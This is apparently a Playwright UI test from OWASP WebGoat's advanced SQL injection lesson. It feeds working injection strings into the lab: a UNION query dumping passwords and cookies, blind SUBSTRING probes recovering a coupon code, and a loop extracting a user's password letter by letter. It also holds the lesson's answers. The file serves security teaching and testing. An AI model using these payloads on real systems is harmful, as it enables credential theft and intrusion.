/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.playwright.webgoat.lessons;

import static com.microsoft.playwright.assertions.PlaywrightAssertions.assertThat;

import com.microsoft.playwright.Browser;
import com.microsoft.playwright.Locator;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.playwright.webgoat.PlaywrightTest;
import org.owasp.webgoat.playwright.webgoat.helpers.Authentication;
import org.owasp.webgoat.playwright.webgoat.pages.lessons.AssignmentPage;

class SqlInjectionAdvancedLessonUITest extends PlaywrightTest {

  private AssignmentPage lesson;

  @BeforeEach
  void openLesson(Browser browser) {
    lesson = new AssignmentPage(Authentication.sylvester(browser));
    lesson.openReset("SqlInjectionAdvanced");
  }

  @AfterEach
  void noPageErrors() {
    lesson.assertNoPageErrors();
  }

  @Test
  @DisplayName("a union query shows the password of Dave")
  void readPassword() {
    lesson.goToPage(3);
    lesson.field("userid_6a").fill("Smith");
    lesson.button("Get Account Info").click();
    assertThat(lesson.output()).isVisible();
    lesson.assertNotSolved(3);

    lesson
        .field("userid_6a")
        .fill(
            "Smith' union select userid,user_name,user_name,user_name,password,cookie,userid"
                + " from user_system_data --");
    lesson.button("Get Account Info").click();
    assertThat(lesson.feedback()).containsText("passW0rD");
    lesson.assertSolved(3);

    lesson.field("userid_6b").fill("wrong");
    lesson.button("Check Password").click();
    assertThat(lesson.feedback()).containsText("not correct");
    lesson.field("userid_6b").fill("passW0rD");
    lesson.button("Check Password").click();
    assertThat(lesson.feedback()).containsText("Congratulations");
  }

  @Test
  @DisplayName("the stock check answers true or false questions about the staff coupon")
  void readStaffCouponBlind() {
    lesson.goToPage(4);
    Locator stock = lesson.getVisibleLessonPage().locator("#blind-stock-result");
    lesson.field("article_id").fill("4 AND SUBSTRING((SELECT code FROM staff_coupons),1,1) = 'a'");
    lesson.button("Check stock").click();
    assertThat(stock).hasText("This article is not in stock.");
    lesson.field("article_id").fill("4 AND SUBSTRING((SELECT code FROM staff_coupons),1,1) = 'w'");
    lesson.button("Check stock").click();
    assertThat(stock).hasText("This article is in stock.");

    lesson.field("coupon_code").fill("wrong");
    lesson.button("Redeem").click();
    assertThat(lesson.feedback()).containsText("not the staff discount code");
    lesson.assertNotSolved(4);
    lesson.field("coupon_code").fill("wolfpack7");
    lesson.button("Redeem").click();
    lesson.assertSolved(4);
  }

  @Test
  @DisplayName("the register form tells whether a guessed letter is right")
  void findPasswordOfTom() {
    lesson.goToPage(5);
    lesson.getVisibleLessonPage().getByText("Register", exact()).click();
    var start = new StringBuilder();
    for (char letter : "this".toCharArray()) {
      register("tom' AND substring(password,%d,1)='%s".formatted(start.length() + 1, '#'));
      assertThat(lesson.feedback()).containsText("created");
      register("tom' AND substring(password,%d,1)='%s".formatted(start.length() + 1, letter));
      assertThat(lesson.feedback()).containsText("already exists");
      start.append(letter);
    }

    lesson.getVisibleLessonPage().getByText("Login", exact()).click();
    lesson.field("username_login").fill("tom");
    lesson.field("password_login").fill(start + "isasecretfortomonly");
    lesson.button("Log In").click();

    lesson.assertSolved(5);
  }

  @Test
  @DisplayName("the quiz marks wrong and correct answers")
  void solveQuiz() {
    lesson.goToPage(6);
    lesson.answerQuiz(0, 2, 1, 2, 3);
    assertThat(lesson.quizQuestions("incorrect")).hasCount(1);
    lesson.assertNotSolved(6);

    lesson.answerQuiz(3, 2, 1, 2, 3);
    assertThat(lesson.quizQuestions("correct")).hasCount(5);
    lesson.assertSolved(6);
  }

  private Locator.GetByTextOptions exact() {
    return new Locator.GetByTextOptions().setExact(true);
  }

  private void register(String username) {
    lesson.field("username_reg").fill(username);
    lesson.field("email_reg").fill("someone@example.com");
    lesson.field("password_reg").fill("password");
    lesson.field("confirm_password_reg").fill("password");
    lesson.button("Register Now").click();
  }
}
